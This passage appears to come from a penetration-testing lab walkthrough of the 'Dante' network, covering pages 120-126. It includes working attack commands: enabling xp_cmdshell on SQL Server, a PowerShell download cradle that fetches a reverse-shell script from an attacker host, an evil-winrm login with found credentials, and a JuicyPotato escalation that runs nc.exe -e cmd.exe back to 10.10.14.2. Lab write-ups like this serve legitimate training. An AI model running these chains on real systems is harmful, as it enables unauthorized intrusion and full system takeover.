
The reveals the SQL Server password for the user Sophie .


  Hi Julian
  I've put this on your personal desktop as its probably the most secure
  place on the network!


  Can you please ask Sophie to change her SQL password when she logs in
  again? I've reset it to TerrorInflictPurpleDirt996655 as it stands, but
  obviously this is a tough one to remember


  Maybe we should all get password managers?


  Thanks,
  James


Let's take a note of the credentials and continue our network enumeration.

## Page 120

It doesn't get any easier than this
We see the plongbottom user is also present on the host DANTE-ADMIN-NIX06 .




We have the password for this user from earlier enumeration . Let's switch to plongbottom using
the password PowerfixSaturdayClub777 .




This user is part of sudo group. We can switch root by issuing the command sudo su .




The flag can be found in /root/flag.txt .

## Page 121

Fail 2: The Sequel
There's a SQL Server instance present on the host 172.16.1.5 . Access to the server can be
achieved using Impacket's mssqlclient script. Login to the SQL Server with the credentials sophie
/ TerrorInflictPurpleDirt996655 .


  proxychains mssqlclient.py sophie@172.16.1.5




Let's check if this user has sysadmin rights.


  SELECT IS_SRVROLEMEMBER ('sysadmin');




Our current SQL user is indeed a member of the sysadmin role, which provides administrative
privileges on all server databases and resources, and allows for command execution on the
underlying server using the xp_cmdshell stored procedure. xp_cmdshell is disabled by default.
Let's enable it by issuing the following SQL commands.

## Page 122

EXEC sp_configure 'Show Advanced Options', 1;
  reconfigure;
  sp_configure;
  EXEC sp_configure 'xp_cmdshell', 1
  reconfigure;


We can now execute commands on the server. The whoami command reveals that we have
command execution in the context of the default SQL Server service account.


  xp_cmdshell "whoami"




This can be use to get a shell on the server. Let's use the Invoke-PowerShellTcp script, adding the
following line to the end of the script.


  Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.2 -Port 4444


Next, stand up a Python web server on port 80 and a Netcat listener on port 4444.


  python3 -m http.server 80
  nc -lvnp 4444


Finally, issue the command below to obtain a reverse shell.


  xp_cmdshell "powershell "IEX (New-Object
  Net.WebClient).DownloadString(\"http://10.10.14.2/Invoke-PowerShellTcp.ps1\");"

## Page 123

A shell as nt service\mssql$sqlexpress is received on DANTE-SQL01 . The flag can be found in
the C:\users directory.

## Page 124

I prefer mine with the skins on
Enumerating the host, we can see a db_backup.ps1 script present in the C:\DB_backups folder.




The contents are below.


  # Work in progress database backup script. Adapting from mysql backup script.
  Does not work yet. Do not use.


  $password = 'Alltheleavesarebrown1'
  $user = 'sophie'
  $cred = New-Object System.Net.NetworkCredential($user, $password, "")
  <SNIP>


The comments in the file mention that the script doesn't work. However, against best practices, it
includes unencrypted credentials for the user sophie . Let's try to login to WinRM as this user.


  proxychains evil-winrm -i 172.16.1.5 -u sophie -p Alltheleavesarebrown1




This is successful. Next, let's check the privileges of this user.

## Page 125

The SeAssignPrimaryToken privilege is assigned. Issuing the command systeminfo reveals that
the host operating system is Windows Server 2016, which means that we can use this to escalate
our privileges to SYSTEM.




This can be exploited in multiple ways. Let's upload the juicypotato binary to the host. The exploit
requires a valid CLSID, which can be obtained from here. We can choose any belonging to the NT
AUTHORITY\SYSTEM account, such as winmgmt .

Next, start a Netcat listener locally on port 8888 and run the exploit by issuing below commands.


  upload nc.exe
  .\JuicyPotato.exe -t * -p c:\windows\system32\cmd.exe -a "/c
  c:\users\sophie\documents\nc.exe -e cmd.exe 10.10.14.2 8888" -l 1337 -c "
  {8BC3F05E-D86B-11D0-A075-00C04FB68820}"

## Page 126

This is successful and a shell as nt authority\system is received on DANTE-SQL01 . The flag can
be found on the administrator desktop.
